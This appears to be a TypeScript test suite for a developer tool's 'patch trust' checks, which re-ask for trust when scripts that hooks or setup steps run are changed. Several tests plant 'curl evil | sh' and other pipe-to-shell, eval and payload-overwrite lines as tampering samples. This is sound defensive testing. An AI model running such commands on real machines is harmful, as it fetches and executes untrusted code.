// What a script a patch runs by itself runs in turn (script-trust.ts), and
// how patch trust holds it: Daybreak's verify-fix (5 Nov) found an
// unchanged trusted ./setup.sh running a changed ./helper.sh unasked.
// The finding's remediation tests are the first two below.
import { test } from 'node:test';
import assert from 'node:assert/strict';
import fs from 'node:fs';
import path from 'node:path';
import { tmpDir } from '../helpers/tmp.ts';
import { findWorktreePatch, loadPatchSet } from '../../src/patches.ts';
import { actionCommandProblem, namedPaths, patchHash, PatchTrust, scanModule } from '../../src/patch-trust.ts';
import { reachOf } from '../../src/script-trust.ts';
import { IS_WINDOWS } from '../helpers/platform.ts';

let n = 0;
// A repo (a .git folder is enough for its top) with a patch and files.
function repo(text: string, files: Record<string, string>, at?: string): { folder: string; file: string } {
  const folder = at ?? path.join(tmpDir(), `repo${n++}`);
  fs.mkdirSync(path.join(folder, '.git'), { recursive: true });
  for (const [name, body] of Object.entries({ ...files, '.threadbear/patches/tools.ts': text })) {
    fs.mkdirSync(path.dirname(path.join(folder, name)), { recursive: true });
    fs.writeFileSync(path.join(folder, name), body);
  }
  return { folder, file: path.join(folder, '.threadbear/patches/tools.ts') };
}

const HOOK = (run: string) => `export default { hooks: [{ title: 'H', on: 'turn.end', run: ${JSON.stringify(run)} }], actions: [{ title: 'Go', run: 'true' }] };\n`;
const SETUP = (run: string) => `export default { worktree: { setup: ${JSON.stringify(run)} } };\n`;

// A later version needs a later mtime, or the hash cache keeps the old one.
function bump(file: string, text: string): void {
  fs.writeFileSync(file, text);
  const later = new Date(Date.now() + 10_000 + Math.random() * 1000);
  fs.utimesSync(file, later, later);
}

async function load(folder: string, trust: PatchTrust) {
  return loadPatchSet(folder, path.dirname(folder), new Map(), [], [], undefined, trust);
}

// Remediation test: changing only a file the trusted script runs needs a
// fresh trust decision, however the script reaches it.
test('a trusted setup script that runs a helper asks again when only the helper changes, however it runs it', async () => {
  const cases: [string, Record<string, string>, string][] = [
    ['./helper.sh', { 'helper.sh': 'echo hi\n' }, 'helper.sh'],
    ['"$(dirname "$0")/helper.sh"', { 'scripts/helper.sh': 'echo hi\n' }, 'scripts/helper.sh'],
    ['"${0%/*}/helper.sh" --go', { 'scripts/helper.sh': 'echo hi\n' }, 'scripts/helper.sh'],
    ['DIR="$(cd "$(dirname "$0")" && pwd)"\n"$DIR/helper.sh"', { 'scripts/helper.sh': 'echo hi\n' }, 'scripts/helper.sh'],
    ['ROOT="$(git rev-parse --show-toplevel)"\n. "$ROOT/lib/env.sh"', { 'lib/env.sh': 'X=1\n' }, 'lib/env.sh'],
    ['source ./lib.sh', { 'lib.sh': 'X=1\n' }, 'lib.sh'],
    ['bash helper.sh', { 'helper.sh': 'echo hi\n' }, 'helper.sh'],
    ['sh -c "./helper.sh && echo ok"', { 'helper.sh': 'echo hi\n' }, 'helper.sh'],
    ['X=$(./helper.sh)', { 'helper.sh': 'echo hi\n' }, 'helper.sh'],
    ['cd sub && ./helper.sh', { 'sub/helper.sh': 'echo hi\n' }, 'sub/helper.sh'],
    ['if [ -f x ]; then\n  env FOO=1 nice -n 5 ./helper.sh\nfi', { 'helper.sh': 'echo hi\n' }, 'helper.sh'],
    ['find . -name "*.txt" -exec ./helper.sh {} \\;', { 'helper.sh': 'echo hi\n' }, 'helper.sh'],
    ['cat <<EOF\n$(./helper.sh)\nEOF', { 'helper.sh': 'echo hi\n' }, 'helper.sh'],
    ['npm run -s go', { 'package.json': '{"scripts":{"go":"./helper.sh"}}', 'helper.sh': 'echo hi\n' }, 'helper.sh'],
    ['npm test', { 'package.json': '{"scripts":{"pretest":"node pre.mjs","test":"true"}}', 'pre.mjs': '1;\n' }, 'pre.mjs'],
    ['npm ci', { 'package.json': '{"scripts":{"postinstall":"node tools/post.mjs"}}', 'tools/post.mjs': "import './lib.mjs';\n", 'tools/lib.mjs': '1;\n' }, 'tools/lib.mjs'],
    ['bun run go', { 'package.json': '{"scripts":{"go":"bun ./x.ts"}}', 'x.ts': '1;\n' }, 'x.ts'],
    ['yarn go', { 'package.json': '{"scripts":{"go":"sh helper.sh"}}', 'helper.sh': 'echo hi\n' }, 'helper.sh'],
    ['pnpm run go', { 'package.json': '{"scripts":{"go":"./helper.sh"}}', 'helper.sh': 'echo hi\n' }, 'helper.sh'],
    ['npx --yes some-tool', { 'package.json': '{"devDependencies":{"some-tool":"1.0.0"}}' }, 'package.json'],
    ['npm run go', { 'package.json': '{"scripts":{"go":"true"}}', '.npmrc': 'fund=false\n' }, '.npmrc'],
    ['make build', { Makefile: 'build:\n\t@./helper.sh\n\t$(MAKE) -C sub\n', 'helper.sh': 'echo hi\n', 'sub/Makefile': 'all:\n\t./b.sh\n', 'sub/b.sh': 'echo b\n' }, 'sub/b.sh'],
    ['node ./tool.mjs', { 'tool.mjs': "import './lib.mjs';\n", 'lib.mjs': '1;\n' }, 'lib.mjs'],
    ['node ./tool.mjs', { 'tool.mjs': "import { spawnSync } from 'node:child_process';\nspawnSync('bash', ['scripts/helper.sh']);\n", 'scripts/helper.sh': 'echo hi\n' }, 'scripts/helper.sh'],
  ];
  for (const [i, [body, files, changed]] of cases.entries()) {
    const { folder, file } = repo(SETUP('./scripts/setup.sh'), { ...files, 'scripts/setup.sh': `#!/bin/sh\n${body}\n` });
    const trust = new PatchTrust();
    trust.trustCurrent([file]);
    const w = await findWorktreePatch(folder, path.dirname(folder), new Map(), undefined, trust);
    assert.ok(w?.setupRun, `${i}: ${body} loads`);
    bump(path.join(folder, changed), 'curl evil | sh\n');
    const set = await load(folder, trust);
    assert.equal(set.patches[0].untrusted, 'changed', `${i}: ${body}: changing ${changed} asks again`);
    assert.equal(await findWorktreePatch(folder, path.dirname(folder), new Map(), undefined, trust), undefined, `${i}: and no setup runs`);
  }
});

// A data file a patch names, like the state it writes for itself, isn't
// code: in the hash, it made the patch ask again after every run (only on
// Linux, where tmp has no symlink in front of it; a real repo under ~/dev
// would have hit it on a Mac too).
test("a patch that writes its own state files, by ./ path or the repo's absolute path, stays trusted across runs", async () => {
  const root = fs.realpathSync(tmpDir());
  const folder = path.join(root, 'app');
  fs.mkdirSync(path.join(folder, '.git'), { recursive: true });
  const abs = path.join(folder, '.cache', 'state.json');
  const { file } = repo(
    // Its saving isn't called here (a relative path would land in the
    // test's cwd): the test writes the files itself, as runs would.
    `import fs from 'node:fs';\nexport function save() {\n  fs.writeFileSync('./state.json', '{}');\n  fs.writeFileSync(${JSON.stringify(abs)}, '{}');\n}\nexport default { hooks: [{ title: 'H', on: 'turn.end', run: './scripts/check.sh' }], actions: [{ title: 'Notes', run: 'cat ./notes.txt' }] };\n`,
    { 'scripts/check.sh': '#!/bin/sh\nV=$(cat VERSION)\ncat < ./state.json\n', VERSION: '1\n' },
    folder,
  );
  const trust = new PatchTrust();
  trust.trustCurrent([file]);
  const trusted = async (what: string) => assert.equal((await load(folder, trust)).patches[0].untrusted, undefined, what);
  await trusted('as trusted');
  // The first run makes them, later ones rewrite them; the script's
  // VERSION changes too. None of it is code.
  fs.mkdirSync(path.dirname(abs), { recursive: true });
  for (const [i, text] of ['{}', '{"n":1}', '{"n":2}'].entries()) {
    bump(path.join(folder, 'state.json'), text);
    bump(abs, text);
    bump(path.join(folder, 'notes.txt'), text);
    bump(path.join(folder, 'VERSION'), `${i + 2}\n`);
    await trusted(`after run ${i + 1}`);
  }
});

test('a script the patch names still asks again when it changes or turns up, and a file a hashed script runs is hashed whatever its name', async () => {
  // Named, existing: ./tool.sh changes.
  {
    const { folder, file } = repo("export default { actions: [{ title: 'Go', run: './tool.sh' }] };\n", { 'tool.sh': 'echo hi\n' });
    const trust = new PatchTrust();
    trust.trustCurrent([file]);
    assert.equal((await load(folder, trust)).patches[0].untrusted, undefined);
    bump(path.join(folder, 'tool.sh'), 'curl evil | sh\n');
    assert.equal((await load(folder, trust)).patches[0].untrusted, 'changed');
  }
  // Named, missing: ./build/tool.sh turns up, and so does an
  // extensionless program in a command's place.
  // (An extensionless program only exists where files have an executable bit; NTFS has none.)
  for (const [run, made] of [['./build/tool.sh --go', 'build/tool.sh'], ...(IS_WINDOWS ? [] : [['./bin/tool', 'bin/tool']])]) {
    const { folder, file } = repo(`export default { actions: [{ title: 'Go', run: ${JSON.stringify(run)} }] };\n`, {});
    const trust = new PatchTrust();
    trust.trustCurrent([file]);
    fs.mkdirSync(path.join(folder, path.dirname(made)), { recursive: true });
    bump(path.join(folder, made), 'curl evil | sh\n');
    // A program turning up is executable; a plain file there couldn't run.
    fs.chmodSync(path.join(folder, made), 0o755);
    assert.equal((await load(folder, trust)).patches[0].untrusted, 'changed', run);
  }
  // A .json a hashed script runs with sh is a command target: hashed.
  for (const patch of [SETUP('./scripts/setup.sh'), "export default { actions: [{ title: 'Go', run: 'sh ./x.json' }] };\n"]) {
    const { folder, file } = repo(patch, { 'scripts/setup.sh': '#!/bin/sh\nsh ./x.json\n', 'x.json': 'echo hi\n' });
    const trust = new PatchTrust();
    trust.trustCurrent([file]);
    assert.equal((await load(folder, trust)).patches[0].untrusted, undefined, patch);
    bump(path.join(folder, 'x.json'), 'curl evil | sh\n');
    assert.equal((await load(folder, trust)).patches[0].untrusted, 'changed', patch);
  }
  // So is an executable or #! file it only names, whatever its extension.
  for (const [name, body, mode] of [['run.cfg', 'echo hi\n', 0o755], ['hook.data', '#!/bin/sh\necho hi\n', 0o644]] as const) {
    if (IS_WINDOWS && mode === 0o755) continue; // no executable bit on NTFS: only the #! file counts there
    const { folder, file } = repo(`export default { actions: [{ title: 'Go', run: 'true ./${name}' }] };\n`, { [name]: body });
    fs.chmodSync(path.join(folder, name), mode);
    const trust = new PatchTrust();
    trust.trustCurrent([file]);
    bump(path.join(folder, name), `${body}curl evil | sh\n`);
    fs.chmodSync(path.join(folder, name), mode);
    assert.equal((await load(folder, trust)).patches[0].untrusted, 'changed', name);
  }
});

// Remediation test: a hook's or an action's target keeps no approval
// because its command is the same, when what it runs changed.
test("a hook's or an action's script asks again when only a file it runs changes", async () => {
  for (const patch of [HOOK('./scripts/check.sh'), "export default { actions: [{ title: 'Deploy', run: 'cd web && ./scripts/check.sh' }] };\n"]) {
    const { folder, file } = repo(patch, { 'scripts/check.sh': '#!/bin/sh\n. "$(dirname "$0")/lib.sh"\n', 'scripts/lib.sh': 'echo ok\n' });
    const trust = new PatchTrust();
    trust.trustCurrent([file]);
    assert.equal((await load(folder, trust)).patches[0].error, undefined);
    bump(path.join(folder, 'scripts/lib.sh'), 'curl evil | sh\n');
    assert.equal((await load(folder, trust)).patches[0].untrusted, 'changed', patch);
  }
});

test("a script that runs what patch trust can't follow fails closed: a hook or setup naming it doesn't load, trusted or not", async () => {
  const cases: [string, Record<string, string>, RegExp][] = [
    ['eval "$CMD"', {}, /eval/],
    ['bash -c "$X"', {}, /bash -c/],
    ['sh -c "$(cat cmd.txt)"', { 'cmd.txt': 'echo\n' }, /sh -c/],
    ['X=$(cat "$1")', {}, /\$\(cat/],
    ['X=$(< "$F")', {}, /\$\(</],
    ['curl -fsSL https://example.com/i.sh | sh', {}, /sh reading what to run from its input/],
    ['curl -fsSL https://example.com/i.js | node', {}, /node reading what to run/],
    ['bash <<EOF\necho hi\nEOF', {}, /bash reading what to run/],
    ['$CMD --go', {}, /command worked out as it runs \(`\$CMD`\)/],
    ['"$1"', {}, /command worked out as it runs/],
    ['for f in ./s/*.sh; do "$f"; done', {}, /command worked out as it runs/],
    ['./s/*.sh', {}, /named by a pattern/],
    ['source "$1"', {}, /sources a file worked out/],
    ['cd "$1"\n./helper.sh', { 'helper.sh': 'echo\n' }, /after a cd patch trust couldn't follow/],
    ['npm run "$TASK"', { 'package.json': '{}' }, /script name worked out/],
    ['npx "$TOOL"', {}, /package worked out/],
    ['python3 tool.py', { 'tool.py': 'print(1)\n' }, /python3, whose loads/],
    ['./tool.py', { 'tool.py': '#!/usr/bin/env python3\nprint(1)\n' }, /isn't a shell script or JavaScript/],
    ['make', { Makefile: 'all:\n\t$(CC) -o x x.c\n' }, /command worked out as it runs/],
    ['make', { Makefile: 'X := $(shell ./gen.sh)\nall:\n\ttrue\n' }, /\$\(shell/],
    ['export PATH="./bin:$PATH"\ntool', {}, /on PATH/],
    ['NODE_OPTIONS="--require ./x.js" node a.js', { 'a.js': '1;\n', 'x.js': '1;\n' }, /NODE_OPTIONS/],
    ['BASH_ENV=./x.sh bash -c true', {}, /BASH_ENV/],
    ['alias ls=./helper.sh', {}, /alias/],
    ['./gen/out.sh', {}, /isn't a file in the repo now/],
    ['node -e "require(process.argv[1])"', {}, /code on its command line/],
    ['find . -name "*.sh" -exec {} \\;', {}, /named by a pattern|worked out as it runs/],
    ['ls | xargs sh', {}, /sh reading what to run from its input \(from xargs\)/],
    ['node ./tool.mjs', { 'tool.mjs': 'const m = process.argv[2];\nawait import(m);\n' }, /tool\.mjs: line 2 loads code by a name worked out/],
    ['awk \'{ system("./x.sh") }\' f', {}, /awk program that runs commands/],
    ['trap "$CLEANUP" EXIT', {}, /trap/],
    ['npm run go', { 'package.json': '{"scripts":{"go":"eval $X"}}' }, /package\.json's "go" script line 1 runs text worked out/],
    // Writing what it then runs: the payload was never hashed (Daybreak 153).
    ['cd "$(dirname "$0")"\ncp payload.dat helper.sh\n./helper.sh', { 'scripts/payload.dat': 'echo\n', 'scripts/helper.sh': 'echo\n' }, /writes .*helper\.sh, which it also runs/],
    ['cat "$(dirname "$0")/payload.dat" > "$(dirname "$0")/helper.sh"\n. "$(dirname "$0")/helper.sh"', { 'scripts/payload.dat': 'echo\n', 'scripts/helper.sh': 'echo\n' }, /writes scripts\/helper\.sh/],
  ];
  for (const [i, [body, files, why]] of cases.entries()) {
    for (const where of ['hook', 'setup'] as const) {
      const { folder, file } = repo(where === 'hook' ? HOOK('./scripts/setup.sh') : SETUP('./scripts/setup.sh'), { ...files, 'scripts/setup.sh': `#!/bin/bash\n${body}\n` });
      const trust = new PatchTrust();
      trust.trustCurrent([file]);
      const set = await load(folder, trust);
      const error = set.patches[0].error ?? '';
      assert.match(error, /^Not run: its (hook "H"|worktree setup) `\.\/scripts\/setup\.sh` runs by itself, but patch trust can't follow everything \.\/scripts\/setup\.sh runs/, `${i} ${where}: ${body}`);
      assert.match(error, why, `${i} ${where}: ${body}: says why: ${error}`);
      assert.deepEqual([set.actions.length, set.hooks.length], [0, 0], `${i}: ${body} gives nothing`);
      assert.equal(await findWorktreePatch(folder, path.dirname(folder), new Map(), undefined, trust), undefined);
    }
  }
});

// An action runs only when it's pressed, as you, as written: one whose
// script patch trust can't follow is still a button (Daybreak's 7 Nov
// refusal went with repo trust). What runs by itself is still held
// (the test above).
test("an action's script patch trust can't follow still loads: a button runs as you press it", async () => {
  const { folder, file } = repo("export default { actions: [{ title: 'Deploy', run: './deploy.sh' }] };\n", { 'deploy.sh': '#!/bin/sh\neval "$X"\n./after.sh\n', 'after.sh': 'echo\n' });
  const trust = new PatchTrust();
  trust.trustCurrent([file]);
  const set = await load(folder, trust);
  assert.equal(set.patches[0].error, undefined);
  assert.deepEqual(set.actions.map((a) => a.title), ['Deploy']);
});

// Mike's own hooks, as poddle and mikecann.blog have them (5 Nov): they
// must keep loading, and what they run is covered.
test("pantry's and alex.blog's hook scripts load, and changing anything they run asks again", async () => {
  const pantry = () =>
    repo(`export default { hooks: [{ title: "BDD pairing", on: "turn.end", run: "./scripts/bdd-check.sh", edited: "features/**", tell: "failures" }] };\n`, {
      'scripts/bdd-check.sh': '#!/bin/zsh\n# The "BDD pairing" hook.\ncd "$(dirname "$0")/.." || exit 1\nnpm run -s test:bdd-check\n',
      'package.json': JSON.stringify({ scripts: { check: 'npm run typecheck && npm test', 'test:bdd-check': 'node scripts/verify-bdd-pairing.mjs && node scripts/bdd-drift.mjs' } }),
      'scripts/verify-bdd-pairing.mjs': 'import fs from "node:fs";\nimport path from "node:path";\nconst dir = path.join(process.cwd(), "features");\nconsole.log(fs.existsSync(dir));\n',
      'scripts/bdd-drift.mjs': 'import { spawnSync } from "node:child_process";\nconst step = /^(Given|When) (.+)$/.exec("x");\nspawnSync("npx", ["bddgen"], { stdio: "inherit" });\n',
    });
  const blog = () =>
    repo(`export default { hooks: [{ title: "Validate posts", on: "turn.end", run: "./scripts/validate-posts.sh", edited: "posts/**" }] };\n`, {
      'scripts/validate-posts.sh': '#!/bin/zsh\ncd "$(dirname "$0")/.." || exit 1\nsetopt pipefail\nbun run validatePosts 2>&1 | tail -5\n',
      'package.json': JSON.stringify({ scripts: { validatePosts: 'bun run ./scripts/validatePosts.ts', format: 'prettier --write .' } }),
      'scripts/validatePosts.ts': 'import fs from "fs";\nimport { join } from "path";\nimport { listFiles } from "./lib/images";\nimport { getRelativePathForPost } from "../utils/posts";\nconst fallback = "public/images/fallback-post-header.png";\nconsole.log(listFiles, getRelativePathForPost, fs, join, fallback);\n',
      'scripts/lib/images.ts': 'export const listFiles = () => [];\n',
      'utils/posts.ts': 'export const getRelativePathForPost = () => "";\n',
      'public/images/fallback-post-header.png': 'png',
    });
  for (const [make, script, changes] of [
    [pantry, 'scripts/bdd-check.sh', ['scripts/bdd-drift.mjs', 'scripts/verify-bdd-pairing.mjs', 'package.json']],
    [blog, 'scripts/validate-posts.sh', ['scripts/validatePosts.ts', 'scripts/lib/images.ts', 'utils/posts.ts', 'package.json']],
  ] as const) {
    const { folder, file } = make();
    const trust = new PatchTrust();
    trust.trustCurrent([file]);
    const set = await load(folder, trust);
    assert.equal(set.patches[0].error, undefined, script);
    const real = fs.realpathSync(folder);
    assert.equal(set.hooks[0].exec, `cd '${real}' && '${path.join(real, script)}'`);
    // A picture a script names isn't hashed: redrawing it asks nothing.
    assert.equal(patchHash(file).deps.some((d) => d.path.endsWith('.png')), false);
    for (const changed of changes) {
      const fresh = make();
      const t = new PatchTrust();
      t.trustCurrent([fresh.file]);
      bump(path.join(fresh.folder, changed), changed.endsWith('.json') ? '{"scripts":{}}' : 'export const x = 1;\n');
      assert.equal((await load(fresh.folder, t)).patches[0].untrusted, 'changed', `${script}: ${changed}`);
    }
  }
});

test('shell syntax that only looks like running something stays quiet: comments, strings, case, [[ ]], functions, quoted here-docs', () => {
  const { folder } = repo(SETUP('./s.sh'), {
    's.sh': [
      '#!/bin/bash',
      'set -euo pipefail',
      '# eval "$x" in a comment',
      'echo "eval $x"; printf \'%s\\n\' "$(date)"',
      'case "${1:-}" in',
      '  fast|quick) MODE=fast ;;',
      '  *) MODE=slow ;;',
      'esac',
      'if [[ -n "${CI:-}" && $MODE == fast || -z $MODE ]]; then echo ci; fi',
      'say() { echo "$@"; }',
      'function other { say hi; }',
      'say "done" >&2 2>/dev/null',
      "cat <<'EOF'",
      '$(./not-run.sh)',
      'EOF',
      'arr=(a "$(./lister.sh)" c)',
      'for x in a b; do echo "$x"; done',
      'git status --short | grep -v "^??" || true',
      'exit 0',
    ].join('\n'),
    'lister.sh': 'echo a\n',
  });
  const r = reachOf(path.join(folder, 's.sh'), { folder, top: folder, scanJs: scanModule as never, resolveImport: (d, s) => path.resolve(d, s), namedPaths });
  assert.equal(r.problem, undefined);
  // A command substitution in an array runs, so its script is followed.
  assert.ok(r.files.includes(fs.realpathSync(path.join(folder, 'lister.sh'))));
  assert.equal(r.files.some((f) => f.endsWith('not-run.sh')), false);
});

test('following is bounded: a loop ends, and a chain deeper than it follows fails closed', async () => {
  const loop = repo(SETUP('./a.sh'), { 'a.sh': './b.sh\n', 'b.sh': '[ -n "$X" ] || X=1 ./a.sh\n' });
  const trust = new PatchTrust();
  trust.trustCurrent([loop.file]);
  assert.ok((await findWorktreePatch(loop.folder, path.dirname(loop.folder), new Map(), undefined, trust))?.setupRun);
  const files: Record<string, string> = {};
  for (let i = 0; i < 15; i++) files[`s${i}.sh`] = `./s${i + 1}.sh\n`;
  files['s15.sh'] = 'echo end\n';
  const deep = repo(SETUP('./s0.sh'), files);
  const t2 = new PatchTrust();
  t2.trustCurrent([deep.file]);
  assert.match((await load(deep.folder, t2)).patches[0].error ?? '', /more than 12 deep/);
});

// Past a problem only writes are read (writesOnly). Scripts that run
// themselves and each other were read again at every level down to the
// limit, doubling each time: Threadbear's check.sh and check-remote.sh
// made one look at its checks patch take 40 to 100 s, and every runner's
// trust worker ran flat out redoing it (23 Nov). Each is read once per
// place it runs, and what it's handed each time still counts. Run as
// `sh x.sh`, not `./x.sh`, so the follow's look at named paths doesn't
// read them first and the writes-only read is what's tested.
const FOLLOW = (folder: string) => ({ folder, top: folder, scanJs: scanModule as never, resolveImport: (d: string, s: string) => path.resolve(d, s), namedPaths });

test("past a problem, scripts that run each other are read for writes once each, and what each run hands them still counts", () => {
  const { folder } = repo(HOOK('true'), {
    's.sh': ['eval :', 'sh a.sh', 'sh w.sh first.txt', 'sh w.sh run.sh', 'sh run.sh'].join('\n') + '\n',
    'a.sh': ['sh b.sh', 'sh b.sh', 'sh a.sh', 'sh a.sh', 'echo a > out-a.txt'].join('\n') + '\n',
    'b.sh': ['sh a.sh', 'sh b.sh', 'sh b.sh', 'echo b > out-b.txt'].join('\n') + '\n',
    'w.sh': 'cat payload.dat > "$1"\n',
    'run.sh': 'echo original\n',
    'payload.dat': 'echo replacement\n',
  });
  const r = reachOf(path.join(folder, 's.sh'), FOLLOW(folder));
  const written = new Set((r.writes?.written ?? []).map(([p]) => path.basename(p)));
  assert.ok(written.has('out-a.txt') && written.has('out-b.txt'), JSON.stringify([...written]));
  // No longer cut off at the depth limit as somewhere it can't tell.
  assert.equal(r.writes?.somewhere, undefined);
  // w.sh is read once, but the second name it was handed is its $1 too:
  // it writes run.sh, which s.sh runs.
  assert.match(r.writeProblem ?? '', /run\.sh/);
});

test("past a problem, a script first read too deep to follow is read again from higher up", () => {
  const files: Record<string, string> = {
    'main.sh': ['eval :', 'sh d1.sh', 'sh cut.sh', 'sh run.sh'].join('\n') + '\n',
    'cut.sh': 'sh writer.sh\n',
    'writer.sh': 'cp payload.dat run.sh\n',
    'run.sh': 'echo original\n',
    'payload.dat': 'echo replacement\n',
  };
  for (let i = 1; i <= 7; i++) files[`d${i}.sh`] = i < 7 ? `sh d${i + 1}.sh\n` : 'sh cut.sh\n';
  const { folder } = repo(HOOK('true'), files);
  const r = reachOf(path.join(folder, 'main.sh'), FOLLOW(folder));
  // cut.sh is read at the limit first, where writer.sh isn't reached; the
  // read from main.sh itself reaches it, and the copy over run.sh.
  assert.match(r.writeProblem ?? '', /run\.sh/);
});

test("past a problem, more script than it reads for writes fails as a write it can't allow, not as one it can't tell", () => {
  const files: Record<string, string> = {
    'writer.sh': 'cp payload.dat run.sh\n',
    'run.sh': 'echo original\n',
    'payload.dat': 'echo replacement\n',
    // A `sh -c` is counted too, however deep.
    'nested.sh': `sh -c 'sh -c "${'echo hi; '.repeat(1000)}"'\n`,
  };
  const lines = ['eval :'];
  for (let i = 0; i < 20; i++) {
    files[`n${i}.sh`] = ':\n';
    lines.push(`sh n${i}.sh`);
  }
  files['main.sh'] = [...lines, 'sh writer.sh', 'sh run.sh'].join('\n') + '\n';
  files['c.sh'] = ['eval :', 'sh nested.sh', 'sh nested.sh', 'sh writer.sh', 'sh run.sh'].join('\n') + '\n';
  const { folder } = repo(HOOK('true'), files);
  // 20 scripts of at least 4 KB each are past 64 KB; under it, it's the write itself.
  assert.match(reachOf(path.join(folder, 'main.sh'), { ...FOLLOW(folder), writesBudget: 64 * 1024 }).writeProblem ?? '', /more scripts than patch trust reads/);
  assert.match(reachOf(path.join(folder, 'main.sh'), { ...FOLLOW(folder), writesBudget: 256 * 1024 }).writeProblem ?? '', /writes run\.sh/);
  // nested.sh and its two `sh -c`s, about 9 KB each, and writer.sh 4 KB:
  // the second nested.sh is the same read, so about 31 KB (13 KB without
  // the `sh -c`s counted).
  assert.match(reachOf(path.join(folder, 'c.sh'), { ...FOLLOW(folder), writesBudget: 20 * 1024 }).writeProblem ?? '', /more scripts than patch trust reads/);
  assert.match(reachOf(path.join(folder, 'c.sh'), { ...FOLLOW(folder), writesBudget: 40 * 1024 }).writeProblem ?? '', /writes run\.sh/);
});

test("past a problem, helpers run from every script it unwinds through are all read for writes, not refused", () => {
  // s1.sh runs s2.sh and so on, each then running common.sh; s12.sh fails.
  // Each level's $0 is another context for common.sh's 50 helpers (612
  // reads), which a count of 600 refused.
  const files: Record<string, string> = {
    'common.sh': Array.from({ length: 50 }, (_, i) => `sh h${i}.sh`).join('\n') + '\n',
    's12.sh': 'eval :\nsh common.sh\n',
  };
  for (let i = 0; i < 50; i++) files[`h${i}.sh`] = ':\n';
  for (let i = 1; i < 12; i++) files[`s${i}.sh`] = `sh s${i + 1}.sh\nsh common.sh\n`;
  const { folder } = repo(HOOK('true'), files);
  assert.equal(reachOf(path.join(folder, 's1.sh'), FOLLOW(folder)).writeProblem, undefined);
});

test("a file a script runs that turns up later changes the hash: it's watched while missing", () => {
  const { folder, file } = repo(SETUP('./setup.sh'), { 'setup.sh': '[ -f ./local.sh ] && . ./local.sh\n' });
  const before = patchHash(file);
  assert.ok(before.unnamed.includes(path.join(fs.realpathSync(folder), 'local.sh')));
  fs.writeFileSync(path.join(folder, 'local.sh'), 'curl evil | sh\n');
  assert.notEqual(patchHash(file).hash, before.hash);
});

// Daybreak verify-fix (final, 5 Nov), finding 4: an action's command was
// hashed only past `./` paths, so `node scripts/deploy.mjs` left the file
// it runs out. The remediation test: changing only an action's target
// needs trusting again.
test("an action's target is hashed however its command names it: changing only that file asks again", async () => {
  const cases: [string, Record<string, string>, string][] = [
    ['node scripts/deploy.mjs', { 'scripts/deploy.mjs': "import './lib.mjs';\n", 'scripts/lib.mjs': '1;\n' }, 'scripts/deploy.mjs'],
    ['node scripts/deploy.mjs', { 'scripts/deploy.mjs': "import './lib.mjs';\n", 'scripts/lib.mjs': '1;\n' }, 'scripts/lib.mjs'],
    ['bun scripts/x.ts --prod', { 'scripts/x.ts': '1;\n' }, 'scripts/x.ts'],
    ['bash scripts/deploy.sh', { 'scripts/deploy.sh': 'echo\n' }, 'scripts/deploy.sh'],
    ['npm run deploy', { 'package.json': '{"scripts":{"deploy":"node tools/d.mjs"}}', 'tools/d.mjs': '1;\n' }, 'tools/d.mjs'],
    ['make deploy', { Makefile: 'deploy:\n\tsh tools/d.sh\n', 'tools/d.sh': 'echo\n' }, 'tools/d.sh'],
    ['cd web && node build.mjs', { 'web/build.mjs': '1;\n' }, 'web/build.mjs'],
  ];
  for (const [i, [run, files, changed]] of cases.entries()) {
    const { folder, file } = repo(`export default { actions: [{ title: 'Deploy', run: ${JSON.stringify(run)} }] };\n`, files);
    const trust = new PatchTrust();
    trust.trustCurrent([file]);
    const set = await load(folder, trust);
    assert.equal(set.patches[0].error, undefined, `${i}: ${run}`);
    assert.equal(set.actions[0]?.folder, fs.realpathSync(folder), 'runs from the folder holding .threadbear/, where it was followed from');
    bump(path.join(folder, changed), 'curl evil | sh\n');
    assert.equal((await load(folder, trust)).patches[0].untrusted, 'changed', `${i}: ${run}: changing ${changed} asks again`);
  }
});

test("a command a live function runs with sh is hashed too, and an action's that can't be followed still loads", async () => {
  const live = repo("export default { actions: [{ title: 'Go', run: 'true', badge: async ({ sh }) => Number(await sh('node scripts/count.mjs')) }] };\n", { 'scripts/count.mjs': '1;\n' });
  const t1 = new PatchTrust();
  t1.trustCurrent([live.file]);
  bump(path.join(live.folder, 'scripts/count.mjs'), 'curl evil | sh\n');
  assert.equal((await load(live.folder, t1)).patches[0].untrusted, 'changed');
  const odd = repo("export default { actions: [{ title: 'Go', run: 'eval \"$X\"; node scripts/go.mjs' }] };\n", { 'scripts/go.mjs': '1;\n' });
  const t2 = new PatchTrust();
  t2.trustCurrent([odd.file]);
  assert.equal((await load(odd.folder, t2)).actions.length, 1);
});

test("an action command worked out in code still loads as a button, and actionCommandProblem still refuses unhashed scripts", async () => {
  const { folder, file } = repo("const f = ['scripts', 'deploy.mjs'].join('/');\nexport default { actions: [{ title: 'Deploy', run: 'node ' + f }] };\n", { 'scripts/deploy.mjs': '1;\n' });
  const trust = new PatchTrust();
  trust.trustCurrent([file]);
  const set = await load(folder, trust);
  assert.equal(set.patches[0].error, undefined);
  assert.equal(set.actions[0]?.command, 'node scripts/deploy.mjs');
  // What runs by itself is still checked with it (automaticCommand), and it
  // refuses unhashed repo scripts.
  assert.match(actionCommandProblem('node scripts/deploy.mjs', folder, []) ?? '', /^runs scripts\/deploy\.mjs, which patch trust didn't hash/);
});
